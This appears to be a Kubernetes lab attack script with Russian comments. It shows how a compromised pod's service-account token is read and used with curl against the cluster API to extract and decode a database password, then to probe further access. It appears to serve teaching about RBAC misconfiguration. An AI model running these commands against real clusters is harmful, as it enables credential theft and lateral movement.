#!/usr/bin/env bash
# Атака 02: атакующий получил выполнение команд в поде webapp (например, через RCE),
# забирает токен сервисного аккаунта и ходит с ним в API кластера.
set -uo pipefail
NS=lab; POD=webapp
SA=/var/run/secrets/kubernetes.io/serviceaccount

echo "== 1. Токен смонтирован в контейнер"
kubectl -n $NS exec $POD -- sh -c "ls -l $SA/; echo; cut -c1-8 $SA/token; echo '... (токен обрезан)'"

echo "== 2. Читаем секреты неймспейса с украденным токеном (прямой вызов API)"
kubectl -n $NS exec $POD -- sh -c "
  TOKEN=\$(cat $SA/token)
  curl -sk -m10 -H \"Authorization: Bearer \$TOKEN\" \
    https://\$KUBERNETES_SERVICE_HOST/api/v1/namespaces/$NS/secrets/db-credentials \
  | grep -E '\"(username|password)\"'
  echo '--- расшифровка password:'
  curl -sk -m10 -H \"Authorization: Bearer \$TOKEN\" \
    https://\$KUBERNETES_SERVICE_HOST/api/v1/namespaces/$NS/secrets/db-credentials \
  | grep '\"password\"' | cut -d'\"' -f4 | base64 -d > /tmp/pw.txt; cat /tmp/pw.txt; echo
  if [ \"\$(cat /tmp/pw.txt)\" = 'Sup3rS3cret-lab-only' ]; then echo 'ATTACK-RESULT: success'; else echo 'ATTACK-RESULT: failed'; fi
"

echo "== 3. Разведка: что ещё можно (чтение подов, а kube-system запрещено)"
kubectl -n $NS exec $POD -- sh -c "
  TOKEN=\$(cat $SA/token)
  curl -sk -m10 -o /dev/null -w 'pods in lab: HTTP %{http_code}\n' -H \"Authorization: Bearer \$TOKEN\" \
    https://\$KUBERNETES_SERVICE_HOST/api/v1/namespaces/$NS/pods
  curl -sk -m10 -o /dev/null -w 'secrets in kube-system: HTTP %{http_code}\n' -H \"Authorization: Bearer \$TOKEN\" \
    https://\$KUBERNETES_SERVICE_HOST/api/v1/namespaces/kube-system/secrets
"
